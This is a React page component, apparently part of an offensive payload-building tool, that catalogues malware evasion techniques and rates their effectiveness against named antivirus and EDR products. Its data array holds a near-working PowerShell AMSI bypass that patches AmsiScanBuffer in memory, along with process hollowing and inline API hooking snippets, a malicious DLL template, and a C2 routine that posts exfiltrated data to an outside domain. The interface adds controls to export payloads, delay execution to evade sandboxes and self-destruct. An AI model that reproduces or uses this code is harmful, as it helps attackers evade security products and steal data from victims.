import { useState } from 'react';
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Card, CardContent } from "@/components/ui/card";
import { Select, SelectTrigger, SelectValue, SelectContent, SelectItem } from "@/components/ui/select";
import { Badge } from "@/components/ui/badge";
import { Dialog, DialogContent, DialogHeader, DialogTitle, DialogDescription, DialogFooter } from "@/components/ui/dialog";
import { Tabs, TabsList, TabsTrigger, TabsContent } from "@/components/ui/tabs";
import { Slider } from "@/components/ui/slider";
import { Checkbox } from "@/components/ui/checkbox";
import { Switch } from "@/components/ui/switch";
import { Tooltip, TooltipContent, TooltipProvider, TooltipTrigger } from "@/components/ui/tooltip";
import { Separator } from "@/components/ui/separator";
import { Progress } from "@/components/ui/progress";

const EvasionTechniques = () => {
  const [searchQuery, setSearchQuery] = useState("");
  const [categoryFilter, setCategoryFilter] = useState("all");
  const [compatibilityFilter, setCompatibilityFilter] = useState("all");
  const [effectivenessFilter, setEffectivenessFilter] = useState("all");
  const [detailsOpen, setDetailsOpen] = useState(false);
  const [selectedTechnique, setSelectedTechnique] = useState<string | null>(null);
  const [activeCategory, setActiveCategory] = useState("anti-virus");
  const [configOpen, setConfigOpen] = useState(false);

  // Sample evasion techniques data
  const evasionTechniques = [
    {
      id: "tech-001",
      name: "String Encryption",
      category: "anti-virus",
      description: "Encrypts strings within payloads to avoid signature detection of common commands and strings.",
      effectiveness: "High",
      compatibility: ["Windows Defender", "Avast", "AVG", "Norton"],
      details: "String encryption works by obfuscating text data that might be flagged by signature-based detection systems. The technique uses various encryption algorithms to transform plaintext strings into encrypted formats that are decrypted only at runtime.",
      implementation: "// C# String Encryption Implementation\npublic static string Encrypt(string plainText, byte[] key)\n{\n    using (var aes = Aes.Create())\n    {\n        aes.Key = key;\n        aes.GenerateIV();\n        // Implementation continues...\n    }\n}",
      requirements: ["Encryption key management", "Runtime decryption capability"],
      detectionRisk: "Medium",
      configOptions: ["AES-256", "XOR", "Custom algorithm"]
    },
    {
      id: "tech-002",
      name: "Payload Obfuscation",
      category: "anti-virus",
      description: "Obfuscates the payload code to make it harder for static analysis to identify malicious patterns.",
      effectiveness: "High",
      compatibility: ["All AVs"],
      details: "Payload obfuscation involves transforming code structure while maintaining functionality. This includes variable/function renaming, dead code insertion, control flow obfuscation, and metamorphic code generation.",
      implementation: "function obfuscate(code) {\n  // Split code into tokens\n  const tokens = tokenize(code);\n  \n  // Apply various obfuscation techniques\n  const obfuscatedTokens = applyObfuscationTechniques(tokens);\n  \n  // Reassemble code\n  return reassemble(obfuscatedTokens);\n}",
      requirements: ["Code parsing capability", "Transformation rules"],
      detectionRisk: "Medium-Low",
      configOptions: ["Light obfuscation", "Medium obfuscation", "Heavy obfuscation"]
    },
    {
      id: "tech-003",
      name: "Code Polymorphism",
      category: "anti-virus",
      description: "Dynamically changes code structure while maintaining the same functionality.",
      effectiveness: "Very High",
      compatibility: ["Windows Defender", "McAfee", "Symantec"],
      details: "Code polymorphism is an advanced technique that creates functionally equivalent but structurally different code variants with each execution. This prevents signature-based detection by ensuring the code's appearance changes while its behavior remains consistent.",
      implementation: "class Polymorphic {\n  constructor() {\n    this.templates = [\n      // Multiple code templates that achieve the same result\n    ];\n  }\n  \n  generate() {\n    const template = this.templates[Math.floor(Math.random() * this.templates.length)];\n    return this.customize(template);\n  }\n}",
      requirements: ["Multiple code templates", "Runtime code generation"],
      detectionRisk: "Low",
      configOptions: ["Mutation rate", "Template selection", "Custom generators"]
    },
    {
      id: "tech-004",
      name: "Dead Code Insertion",
      category: "anti-virus",
      description: "Adds irrelevant code blocks to confuse signature-based detections.",
      effectiveness: "Medium",
      compatibility: ["All AVs"],
      details: "Dead code insertion works by adding non-functional or never-executed code segments that appear legitimate but serve only to change the overall signature of the payload. This technique increases code complexity without affecting functionality.",
      implementation: "function insertDeadCode(code) {\n  const deadCodeSnippets = [\n    'for(int i=0; i<10; i++) { int x = i * 2; }',\n    'string unused = \"This is never used\";',\n    // More snippets...\n  ];\n  \n  // Insert at random positions\n  return insertAtRandomPositions(code, deadCodeSnippets);\n}",
      requirements: ["Library of benign code snippets"],
      detectionRisk: "Medium-High",
      configOptions: ["Insertion frequency", "Code snippet complexity"]
    },
    {
      id: "tech-005",
      name: "Process Hollowing",
      category: "memory-scanning",
      description: "Creates a legitimate process in suspended state, then replaces its memory with malicious code.",
      effectiveness: "High",
      compatibility: ["Windows Defender", "Kaspersky", "BitDefender"],
      details: "Process hollowing is a technique where a legitimate process is created in a suspended state, its memory is unmapped and replaced with malicious code, and then the process is resumed. This allows malicious code to execute under the context of a legitimate process.",
      implementation: "// Process Hollowing Implementation\nCREATE_SUSPENDED = 0x4;\nZwUnmapViewOfSection = GetProcAddress(...);\n\n// Create process in suspended state\nCreateProcess(NULL, \"legitimate.exe\", ..., CREATE_SUSPENDED, ...);\n\n// Unmap memory\nZwUnmapViewOfSection(processHandle, baseAddress);\n\n// Allocate and write new code\n// Resume thread",
      requirements: ["Admin privileges", "Knowledge of PE file format"],
      detectionRisk: "Medium",
      configOptions: ["Target process selection", "Memory allocation strategy"]
    },
    {
      id: "tech-006",
      name: "AMSI Bypass",
      category: "amsi-bypass",
      description: "Bypasses the Antimalware Scan Interface to prevent script content scanning.",
      effectiveness: "Very High",
      compatibility: ["Windows Defender", "PowerShell Security"],
      details: "AMSI bypass techniques target Microsoft's Antimalware Scan Interface, which provides a common interface for applications to request scanning of content. By patching AMSI in memory or using reflection to modify its behavior, malicious scripts can avoid detection.",
      implementation: "$Win32 = @\"\nusing System;\nusing System.Runtime.InteropServices;\npublic class Win32 {\n    [DllImport(\"kernel32\")]\n    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);\n    [DllImport(\"kernel32\")]\n    public static extern IntPtr LoadLibrary(string name);\n    [DllImport(\"kernel32\")]\n    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);\n}\n\"@\n\nAdd-Type $Win32\n\n$LoadLibrary = [Win32]::LoadLibrary(\"amsi.dll\")\n$Address = [Win32]::GetProcAddress($LoadLibrary, \"AmsiScanBuffer\")\n$p = 0\n[Win32]::VirtualProtect($Address, [UIntPtr]5, 0x40, [ref]$p)\n$Patch = [Byte[]] (0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)\nSystem.Runtime.InteropServices.Marshal]::Copy($Patch, 0, $Address, 6)",
      requirements: ["PowerShell execution", "Admin privileges (sometimes)"],
      detectionRisk: "Medium-High",
      configOptions: ["Patch method", "Reflection method", "DLL hijacking"]
    },
    {
      id: "tech-007",
      name: "DLL Hijacking",
      category: "dll-hijacking",
      description: "Exploits the DLL search order to load a malicious DLL instead of the legitimate one.",
      effectiveness: "High",
      compatibility: ["Windows Defender", "Symantec", "McAfee"],
      details: "DLL hijacking exploits the Windows DLL search order by placing a malicious DLL in a location that will be searched before the legitimate DLL. When an application attempts to load the legitimate DLL, the malicious one is loaded instead, allowing code execution.",
      implementation: "// 1. Identify an application that loads a DLL using a relative path\n// 2. Create a malicious DLL with the same name\n// 3. Place it in the search path with higher priority\n\n// Example malicious DLL code\n#include <windows.h>\n\nBOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {\n    if (fdwReason == DLL_PROCESS_ATTACH) {\n        // Malicious code here\n        CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)MaliciousFunction, NULL, 0, NULL);\n    }\n    return TRUE;\n}",
      requirements: ["Writable directory in DLL search path", "Target application"],
      detectionRisk: "Medium",
      configOptions: ["Target DLL selection", "Persistence options"]
    },
    {
      id: "tech-008",
      name: "API Hooking",
      category: "edr-evasion",
      description: "Intercepts API calls to modify their behavior or prevent detection.",
      effectiveness: "Very High",
      compatibility: ["CrowdStrike", "SentinelOne", "Carbon Black"],
      details: "API hooking involves intercepting calls to system or security product APIs to modify their behavior. This can be used to bypass security controls by manipulating the data passed to or returned from these APIs, effectively blinding security products.",
      implementation: "// Inline hooking example\nvoid HookFunction(void* originalFunction, void* hookFunction) {\n    // Save first 5+ bytes of original function\n    unsigned char* original = (unsigned char*)originalFunction;\n    memcpy(originalBytes, original, HOOK_SIZE);\n    \n    // Write JMP instruction to our hook\n    DWORD oldProtect;\n    VirtualProtect(original, HOOK_SIZE, PAGE_EXECUTE_READWRITE, &oldProtect);\n    \n    original[0] = 0xE9; // JMP opcode\n    *(DWORD*)(&original[1]) = (DWORD)hookFunction - (DWORD)original - 5;\n    \n    VirtualProtect(original, HOOK_SIZE, oldProtect, &oldProtect);\n}",
      requirements: ["Memory manipulation capabilities", "Knowledge of API internals"],
      detectionRisk: "High",
      configOptions: ["Hook method", "Target APIs", "Unhooking strategy"]
    },
    {
      id: "tech-009",
      name: "Sandbox Detection",
      category: "sandbox-evasion",
      description: "Identifies sandbox environments and alters behavior to avoid analysis.",
      effectiveness: "High",
      compatibility: ["All security products with sandboxing"],
      details: "Sandbox detection techniques identify when code is running in an analysis environment rather than a real user system. Once detected, the code can either terminate or exhibit benign behavior to avoid raising alerts during analysis.",
      implementation: "function detectSandbox() {\n    // Check for virtualization artifacts\n    if (checkVMwareArtifacts() || checkVBoxArtifacts()) return true;\n    \n    // Check for analysis tools\n    if (detectDebuggingTools() || detectMonitoringProcesses()) return true;\n    \n    // Check system characteristics\n    if (lowMemory() || fewProcessesRunning() || noRecentUserActivity()) return true;\n    \n    return false;\n}",
      requirements: ["Environment detection capabilities"],
      detectionRisk: "Medium",
      configOptions: ["Detection methods", "Evasion response", "Time-based triggers"]
    },
    {
      id: "tech-010",
      name: "Traffic Encryption",
      category: "network-based",
      description: "Encrypts network traffic to prevent inspection by security devices.",
      effectiveness: "High",
      compatibility: ["Network IDS/IPS", "Firewalls", "Proxy servers"],
      details: "Traffic encryption techniques protect command and control (C2) communications from network security monitoring. This can involve custom encryption, legitimate protocols like HTTPS, or protocol tunneling to disguise malicious traffic as legitimate communications.",
      implementation: "// Custom encryption for C2 traffic\nfunction encryptTraffic(data, key) {\n    const encrypted = [];\n    for (let i = 0; i < data.length; i++) {\n        // XOR encryption with rotating key\n        encrypted.push(data.charCodeAt(i) ^ key[i % key.length]);\n    }\n    return btoa(String.fromCharCode(...encrypted)); // Base64 encode\n}\n\n// Send encrypted data\nfetch('https://legitimate-looking-domain.com/api/data', {\n    method: 'POST',\n    body: encryptTraffic(JSON.stringify(exfiltratedData), secretKey)\n});",
      requirements: ["Encryption implementation", "Command & control server"],
      detectionRisk: "Low",
      configOptions: ["Encryption algorithm", "Traffic patterns", "Protocol emulation"]
    }
  ];

  // Filter logic (computed inline where needed)

  const getCategoryIcon = (category: string) => {
    switch (category) {
      case "anti-virus": return "fa-shield-virus";
      case "memory-scanning": return "fa-memory";
      case "sandbox-evasion": return "fa-box";
      case "edr-evasion": return "fa-eye-slash";
      case "network-based": return "fa-network-wired";
      case "dll-hijacking": return "fa-file-code";
      case "process-injection": return "fa-syringe";
      case "amsi-bypass": return "fa-terminal";
      default: return "fa-code";
    }
  };

  const getCategoryName = (category: string) => {
    switch (category) {
      case "anti-virus": return "Anti-Virus Evasion";
      case "memory-scanning": return "Memory Scanning Evasion";
      case "sandbox-evasion": return "Sandbox Evasion";
      case "edr-evasion": return "EDR Evasion";
      case "network-based": return "Network-based Evasion";
      case "dll-hijacking": return "DLL Hijacking";
      case "process-injection": return "Process Injection";
      case "amsi-bypass": return "AMSI Bypass";
      default: return category;
    }
  };

  const getEffectivenessColor = (effectiveness: string) => {
    switch (effectiveness) {
      case "Very High": return "bg-emerald-100 text-emerald-800";
      case "High": return "bg-green-100 text-green-800";
      case "Medium": return "bg-yellow-100 text-yellow-800";
      case "Low": return "bg-orange-100 text-orange-800";
      default: return "bg-gray-100 text-gray-800";
    }
  };

  const getEffectivenessValue = (effectiveness: string) => {
    switch (effectiveness) {
      case "Very High": return 95;
      case "High": return 80;
      case "Medium": return 60;
      case "Low": return 40;
      default: return 50;
    }
  };

  const handleViewDetails = (id: string) => {
    setSelectedTechnique(id);
    setDetailsOpen(true);
  };

  const selectedTechniqueData = evasionTechniques.find(technique => technique.id === selectedTechnique);

  const handleApplyTechnique = (id: string) => {
    setSelectedTechnique(id);
    setConfigOpen(true);
  };

  const categoryTechniques = evasionTechniques.filter(technique => technique.category === activeCategory);

  return (
    <>
      <div className="flex-1 flex flex-col overflow-hidden">
        {/* Header */}
        <header className="h-16 border-b border-slate-200 flex items-center justify-between px-6">
          <div className="flex items-center">
            <a
              href="https://readdy.ai/home/235f7c24-052d-4976-b4e8-a344d663d752/c46170bc-d78f-4a3b-bc5d-c63bf8b0c449"
              data-readdy="true"
              className="mr-4 text-slate-500 hover:text-slate-700 cursor-pointer"
            >
              <i className="fas fa-arrow-left"></i>
            </a>
            <h1 className="text-xl font-semibold">Evasion Techniques</h1>
          </div>
          <div className="flex items-center space-x-2">
            <Button variant="outline" className="flex items-center !rounded-button whitespace-nowrap">
              <i className="fas fa-save mr-2"></i>
              Save Configuration
            </Button>
            <Button className="flex items-center !rounded-button whitespace-nowrap">
              <i className="fas fa-file-export mr-2"></i>
              Export Payload
            </Button>
          </div>
        </header>
        {/* Content */}
        <div className="flex-1 overflow-auto p-6">
          <div className="flex gap-6 h-full">
            {/* Techniques Panel */}
            <div className="w-full flex flex-col">
              {/* Search and Filters */}
              <Card className="mb-6">
                <CardContent className="p-6">
                  <div className="flex flex-col space-y-4">
                    <div className="flex items-center space-x-4">
                      <div className="relative flex-1">
                        <Input
                          placeholder="Search techniques by name or description..."
                          className="pl-10"
                          value={searchQuery}
                          onChange={(e) => setSearchQuery(e.target.value)}
                        />
                        <i className="fas fa-search absolute left-3 top-1/2 transform -translate-y-1/2 text-slate-400"></i>
                      </div>
                      <TooltipProvider>
                        <Tooltip>
                          <TooltipTrigger asChild>
                            <Button variant="outline" className="!rounded-button whitespace-nowrap">
                              <i className="fas fa-table mr-2"></i>
                              View as Table
                            </Button>
                          </TooltipTrigger>
                          <TooltipContent>
                            <p>Switch to tabular view</p>
                          </TooltipContent>
                        </Tooltip>
                      </TooltipProvider>
                    </div>
                    <div className="grid grid-cols-3 gap-4">
                      <div>
                        <label className="block text-sm font-medium mb-2">Category</label>
                        <Select value={categoryFilter} onValueChange={setCategoryFilter}>
                          <SelectTrigger>
                            <SelectValue placeholder="All Categories" />
                          </SelectTrigger>
                          <SelectContent>
                            <SelectItem value="all">All Categories</SelectItem>
                            <SelectItem value="anti-virus">Anti-Virus Evasion</SelectItem>
                            <SelectItem value="memory-scanning">Memory Scanning</SelectItem>
                            <SelectItem value="sandbox-evasion">Sandbox Evasion</SelectItem>
                            <SelectItem value="edr-evasion">EDR Evasion</SelectItem>
                            <SelectItem value="network-based">Network-based</SelectItem>
                            <SelectItem value="dll-hijacking">DLL Hijacking</SelectItem>
                            <SelectItem value="process-injection">Process Injection</SelectItem>
                            <SelectItem value="amsi-bypass">AMSI Bypass</SelectItem>
                          </SelectContent>
                        </Select>
                      </div>
                      <div>
                        <label className="block text-sm font-medium mb-2">Compatible With</label>
                        <Select value={compatibilityFilter} onValueChange={setCompatibilityFilter}>
                          <SelectTrigger>
                            <SelectValue placeholder="All Products" />
                          </SelectTrigger>
                          <SelectContent>
                            <SelectItem value="all">All Products</SelectItem>
                            <SelectItem value="Windows Defender">Windows Defender</SelectItem>
                            <SelectItem value="McAfee">McAfee</SelectItem>
                            <SelectItem value="Symantec">Symantec</SelectItem>
                            <SelectItem value="Kaspersky">Kaspersky</SelectItem>
                            <SelectItem value="Avast">Avast</SelectItem>
                            <SelectItem value="AVG">AVG</SelectItem>
                            <SelectItem value="BitDefender">BitDefender</SelectItem>
                            <SelectItem value="CrowdStrike">CrowdStrike</SelectItem>
                            <SelectItem value="SentinelOne">SentinelOne</SelectItem>
                            <SelectItem value="Carbon Black">Carbon Black</SelectItem>
                          </SelectContent>
                        </Select>
                      </div>
                      <div>
                        <label className="block text-sm font-medium mb-2">Effectiveness</label>
                        <Select value={effectivenessFilter} onValueChange={setEffectivenessFilter}>
                          <SelectTrigger>
                            <SelectValue placeholder="All Levels" />
                          </SelectTrigger>
                          <SelectContent>
                            <SelectItem value="all">All Levels</SelectItem>
                            <SelectItem value="Very High">Very High</SelectItem>
                            <SelectItem value="High">High</SelectItem>
                            <SelectItem value="Medium">Medium</SelectItem>
                            <SelectItem value="Low">Low</SelectItem>
                          </SelectContent>
                        </Select>
                      </div>
                    </div>
                  </div>
                </CardContent>
              </Card>
              {/* Category Navigation */}
              <div className="flex overflow-x-auto mb-6 pb-2">
                {Array.from(new Set(evasionTechniques.map(t => t.category))).map((category) => (
                  <div
                    key={category}
                    className={`flex-shrink-0 px-4 py-3 mr-3 rounded-lg cursor-pointer transition-colors ${
                      activeCategory === category ? 'bg-slate-800 text-white' : 'bg-slate-100 text-slate-700 hover:bg-slate-200'
                    }`}
                    onClick={() => setActiveCategory(category)}
                  >
                    <div className="flex items-center">
                      <i className={`fas ${getCategoryIcon(category)} mr-2`}></i>
                      <span className="font-medium">{getCategoryName(category)}</span>
                    </div>
                  </div>
                ))}
              </div>
              {/* Techniques Grid */}
              <div className="grid grid-cols-1 gap-4 overflow-auto pb-6">
                {categoryTechniques.length > 0 ? (
                  categoryTechniques.map((technique) => (
                    <Card key={technique.id} className="overflow-hidden border border-slate-200 hover:border-slate-300 transition-colors">
                      <CardContent className="p-0">
                        <div className="flex items-stretch">
                          <div className="w-16 bg-slate-800 flex items-center justify-center">
                            <i className={`fas ${getCategoryIcon(technique.category)} text-2xl text-white`}></i>
                          </div>
                          <div className="flex-1 p-5">
                            <div className="flex justify-between items-start mb-2">
                              <h3 className="text-lg font-semibold">{technique.name}</h3>
                              <Badge variant="outline" className={`${getEffectivenessColor(technique.effectiveness)}`}>
                                {technique.effectiveness}
                              </Badge>
                            </div>
                            <p className="text-slate-600 mb-4">{technique.description}</p>
                            <div className="flex justify-between items-center">
                              <div className="flex items-center">
                                <span className="text-xs text-slate-500 mr-2">Compatible with:</span>
                                <div className="flex space-x-1">
                                  {technique.compatibility.slice(0, 3).map((product, idx) => (
                                    <Badge key={idx} variant="outline" className="bg-slate-50">
                                      {product}
                                    </Badge>
                                  ))}
                                  {technique.compatibility.length > 3 && (
                                    <Badge variant="outline" className="bg-slate-50">
                                      +{technique.compatibility.length - 3}
                                    </Badge>
                                  )}
                                </div>
                              </div>
                              <div className="flex space-x-2">
                                <Button
                                  variant="outline"
                                  size="sm"
                                  onClick={() => handleViewDetails(technique.id)}
                                  className="!rounded-button whitespace-nowrap"
                                >
                                  <i className="fas fa-info-circle mr-1"></i> Details
                                </Button>
                                <Button
                                  size="sm"
                                  onClick={() => handleApplyTechnique(technique.id)}
                                  className="!rounded-button whitespace-nowrap"
                                >
                                  <i className="fas fa-check-circle mr-1"></i> Apply
                                </Button>
                              </div>
                            </div>
                          </div>
                        </div>
                      </CardContent>
                    </Card>
                  ))
                ) : (
                  <div className="flex flex-col items-center justify-center p-8 bg-slate-50 rounded-lg">
                    <i className="fas fa-search text-3xl text-slate-400 mb-3"></i>
                    <p className="text-slate-600 mb-2">No techniques found in this category</p>
                    <Button
                      variant="outline"
                      onClick={() => setActiveCategory("anti-virus")}
                      className="mt-2 !rounded-button whitespace-nowrap"
                    >
                      View Anti-Virus Techniques
                    </Button>
                  </div>
                )}
              </div>
            </div>
          </div>
        </div>
      </div>

      <Dialog open={detailsOpen} onOpenChange={setDetailsOpen}>
        <DialogContent className="max-w-4xl">
          <DialogHeader>
            <DialogTitle className="text-xl flex items-center">
              <i className={`fas ${selectedTechniqueData ? getCategoryIcon(selectedTechniqueData.category) : 'fa-code'} mr-2 text-slate-700`}></i>
              {selectedTechniqueData?.name}
            </DialogTitle>
            <DialogDescription className="text-base text-slate-900 font-medium mt-1">
              {selectedTechniqueData?.description}
            </DialogDescription>
          </DialogHeader>
          <div className="grid grid-cols-3 gap-4 mb-4">
            <div className="flex flex-col">
              <span className="text-sm text-slate-500 mb-1">Effectiveness</span>
              <div className="flex items-center">
                <Progress value={selectedTechniqueData ? getEffectivenessValue(selectedTechniqueData.effectiveness) : 0} className="h-2 mr-2 flex-1" />
                <Badge variant="outline" className={`${selectedTechniqueData ? getEffectivenessColor(selectedTechniqueData.effectiveness) : ""} w-fit`}>
                  {selectedTechniqueData?.effectiveness}
                </Badge>
              </div>
            </div>
            <div className="flex flex-col">
              <span className="text-sm text-slate-500 mb-1">Category</span>
              <span className="font-medium">{selectedTechniqueData ? getCategoryName(selectedTechniqueData.category) : ""}</span>
            </div>
            <div className="flex flex-col">
              <span className="text-sm text-slate-500 mb-1">Detection Risk</span>
              <span className="font-medium">{selectedTechniqueData?.detectionRisk}</span>
            </div>
          </div>
          <Tabs defaultValue="details">
            <TabsList className="mb-4">
              <TabsTrigger value="details" className="!rounded-button whitespace-nowrap">Details</TabsTrigger>
              <TabsTrigger value="implementation" className="!rounded-button whitespace-nowrap">Implementation</TabsTrigger>
              <TabsTrigger value="configuration" className="!rounded-button whitespace-nowrap">Configuration</TabsTrigger>
              <TabsTrigger value="compatibility" className="!rounded-button whitespace-nowrap">Compatibility</TabsTrigger>
            </TabsList>
            <TabsContent value="details">
              <div className="space-y-4">
                <div>
                  <h3 className="text-sm font-medium mb-2">Detailed Description</h3>
                  <p className="text-slate-700">{selectedTechniqueData?.details}</p>
                </div>
                <div>
                  <h3 className="text-sm font-medium mb-2">Requirements</h3>
                  <ul className="list-disc pl-5 space-y-1">
                    {selectedTechniqueData?.requirements.map((req, index) => (
                      <li key={index} className="text-slate-700">{req}</li>
                    ))}
                  </ul>
                </div>
              </div>
            </TabsContent>
            <TabsContent value="implementation">
              <div className="space-y-4">
                <div className="bg-slate-900 text-slate-100 p-4 rounded-md font-mono text-sm overflow-auto max-h-80">
                  <pre>{selectedTechniqueData?.implementation}</pre>
                </div>
                <div className="flex justify-between">
                  <Button variant="outline" className="!rounded-button whitespace-nowrap">
                    <i className="fas fa-copy mr-2"></i> Copy Code
                  </Button>
                  <Button className="!rounded-button whitespace-nowrap">
                    <i className="fas fa-download mr-2"></i> Download Implementation
                  </Button>
                </div>
              </div>
            </TabsContent>
            <TabsContent value="configuration">
              <div className="space-y-4">
                <div>
                  <h3 className="text-sm font-medium mb-2">Configuration Options</h3>
                  <div className="grid grid-cols-2 gap-4">
                    {selectedTechniqueData?.configOptions.map((option, index) => (
                      <div key={index} className="flex items-center p-3 border rounded-md hover:bg-slate-50 cursor-pointer">
                        <Checkbox id={`option-${index}`} className="mr-2" />
                        <label htmlFor={`option-${index}`} className="text-sm font-medium cursor-pointer">{option}</label>
                      </div>
                    ))}
                  </div>
                </div>
                <div>
                  <h3 className="text-sm font-medium mb-2">Advanced Settings</h3>
                  <Card>
                    <CardContent className="p-4">
                      <div className="space-y-4">
                        <div className="flex justify-between items-center">
                          <label className="text-sm font-medium">Enable Debug Mode</label>
                          <Switch />
                        </div>
                        <div className="flex justify-between items-center">
                          <label className="text-sm font-medium">Self-Destruct After Execution</label>
                          <Switch />
                        </div>
                        <div className="flex justify-between items-center">
                          <label className="text-sm font-medium">Delay Execution</label>
                          <Switch />
                        </div>
                      </div>
                    </CardContent>
                  </Card>
                </div>
              </div>
            </TabsContent>
            <TabsContent value="compatibility">
              <div className="space-y-4">
                <div>
                  <h3 className="text-sm font-medium mb-2">Compatible Security Products</h3>
                  <div className="grid grid-cols-2 gap-4">
                    {selectedTechniqueData?.compatibility.map((product, index) => (
                      <div key={index} className="flex items-center p-3 border rounded-md bg-green-50 border-green-100">
                        <i className="fas fa-check-circle text-green-500 mr-2"></i>
                        <span className="text-sm font-medium">{product}</span>
                      </div>
                    ))}
                  </div>
                </div>
                <div>
                  <h3 className="text-sm font-medium mb-2">Compatibility Notes</h3>
                  <p className="text-slate-700">
                    This technique has been tested against the listed security products in their latest versions as of May 2025.
                    Effectiveness may vary based on specific configurations and updates to the security products.
                    Always test in a controlled environment before deployment.
                  </p>
                </div>
              </div>
            </TabsContent>
          </Tabs>
          <DialogFooter className="flex justify-end space-x-2 mt-4">
            <Button variant="outline" onClick={() => setDetailsOpen(false)} className="!rounded-button whitespace-nowrap">
              Close
            </Button>
            <Button onClick={() => {
              setDetailsOpen(false);
              handleApplyTechnique(selectedTechnique || "");
            }} className="!rounded-button whitespace-nowrap">
              <i className="fas fa-check-circle mr-2"></i> Apply Technique
            </Button>
          </DialogFooter>
        </DialogContent>
      </Dialog>

      <Dialog open={configOpen} onOpenChange={setConfigOpen}>
        <DialogContent className="max-w-2xl">
          <DialogHeader>
            <DialogTitle className="text-xl flex items-center">
              <i className={`fas ${selectedTechniqueData ? getCategoryIcon(selectedTechniqueData.category) : 'fa-code'} mr-2 text-slate-700`}></i>
              Configure {selectedTechniqueData?.name}
            </DialogTitle>
            <DialogDescription className="text-base text-slate-600 mt-1">
              Customize the settings for this evasion technique
            </DialogDescription>
          </DialogHeader>
          <div className="space-y-6">
            {selectedTechniqueData?.category === "anti-virus" && (
              <>
                <div>
                  <label className="block text-sm font-medium mb-2">Encryption Algorithm</label>
                  <Select defaultValue="aes">
                    <SelectTrigger>
                      <SelectValue placeholder="Select algorithm" />
                    </SelectTrigger>
                    <SelectContent>
                      <SelectItem value="aes">AES-256</SelectItem>
                      <SelectItem value="xor">XOR</SelectItem>
                      <SelectItem value="rc4">RC4</SelectItem>
                      <SelectItem value="custom">Custom Algorithm</SelectItem>
                    </SelectContent>
                  </Select>
                </div>
                <div>
                  <label className="block text-sm font-medium mb-2">Obfuscation Level</label>
                  <div className="space-y-3">
                    <Slider defaultValue={[70]} max={100} step={1} />
                    <div className="flex justify-between text-xs text-slate-500">
                      <span>Light (Faster)</span>
                      <span>Medium</span>
                      <span>Heavy (More Secure)</span>
                    </div>
                  </div>
                </div>
                <div>
                  <label className="block text-sm font-medium mb-2">Target Elements</label>
                  <div className="space-y-2">
                    <div className="flex items-center">
                      <Checkbox id="strings" defaultChecked />
                      <label htmlFor="strings" className="ml-2 text-sm">String literals</label>
                    </div>
                    <div className="flex items-center">
                      <Checkbox id="functions" defaultChecked />
                      <label htmlFor="functions" className="ml-2 text-sm">Function names</label>
                    </div>
                    <div className="flex items-center">
                      <Checkbox id="apis" defaultChecked />
                      <label htmlFor="apis" className="ml-2 text-sm">API calls</label>
                    </div>
                    <div className="flex items-center">
                      <Checkbox id="resources" />
                      <label htmlFor="resources" className="ml-2 text-sm">Resource sections</label>
                    </div>
                  </div>
                </div>
              </>
            )}
            {selectedTechniqueData?.category === "amsi-bypass" && (
              <>
                <div>
                  <label className="block text-sm font-medium mb-2">Bypass Method</label>
                  <Select defaultValue="patch">
                    <SelectTrigger>
                      <SelectValue placeholder="Select method" />
                    </SelectTrigger>
                    <SelectContent>
                      <SelectItem value="patch">Memory Patching</SelectItem>
                      <SelectItem value="reflection">Reflection</SelectItem>
                      <SelectItem value="hijack">DLL Hijacking</SelectItem>
                    </SelectContent>
                  </Select>
                </div>
                <div>
                  <label className="block text-sm font-medium mb-2">Target Process</label>
                  <Select defaultValue="powershell">
                    <SelectTrigger>
                      <SelectValue placeholder="Select process" />
                    </SelectTrigger>
                    <SelectContent>
                      <SelectItem value="powershell">PowerShell</SelectItem>
                      <SelectItem value="dotnet">DotNet Runtime</SelectItem>
                      <SelectItem value="wscript">WScript</SelectItem>
                    </SelectContent>
                  </Select>
                </div>
                <div className="flex items-center justify-between">
                  <label className="text-sm font-medium">Persistent Bypass</label>
                  <Switch />
                </div>
              </>
            )}
            {selectedTechniqueData?.category !== "anti-virus" && selectedTechniqueData?.category !== "amsi-bypass" && (
              <div className="flex items-center justify-center p-8 text-slate-500">
                <i className="fas fa-cog fa-spin mr-2"></i>
                <span>Loading configuration options...</span>
              </div>
            )}
            <div>
              <label className="block text-sm font-medium mb-2">Advanced Options</label>
              <Card>
                <CardContent className="p-4">
                  <div className="space-y-3">
                    <div className="flex justify-between items-center">
                      <div>
                        <p className="text-sm font-medium">Self-Defense Mechanisms</p>
                        <p className="text-xs text-slate-500">Add protection against reverse engineering</p>
                      </div>
                      <Switch />
                    </div>
                    <Separator />
                    <div className="flex justify-between items-center">
                      <div>
                        <p className="text-sm font-medium">Delayed Execution</p>
                        <p className="text-xs text-slate-500">Wait before executing to evade sandboxes</p>
                      </div>
                      <Switch />
                    </div>
                  </div>
                </CardContent>
              </Card>
            </div>
          </div>
          <DialogFooter className="flex justify-between items-center mt-4">
            <Button variant="outline" className="!rounded-button whitespace-nowrap">
              <i className="fas fa-undo mr-2"></i> Reset to Defaults
            </Button>
            <div className="flex space-x-2">
              <Button variant="outline" onClick={() => setConfigOpen(false)} className="!rounded-button whitespace-nowrap">
                Cancel
              </Button>
              <Button onClick={() => setConfigOpen(false)} className="!rounded-button whitespace-nowrap">
                <i className="fas fa-check mr-2"></i> Apply Configuration
              </Button>
            </div>
          </DialogFooter>
        </DialogContent>
      </Dialog>
    </>
  );
};

export default EvasionTechniques;
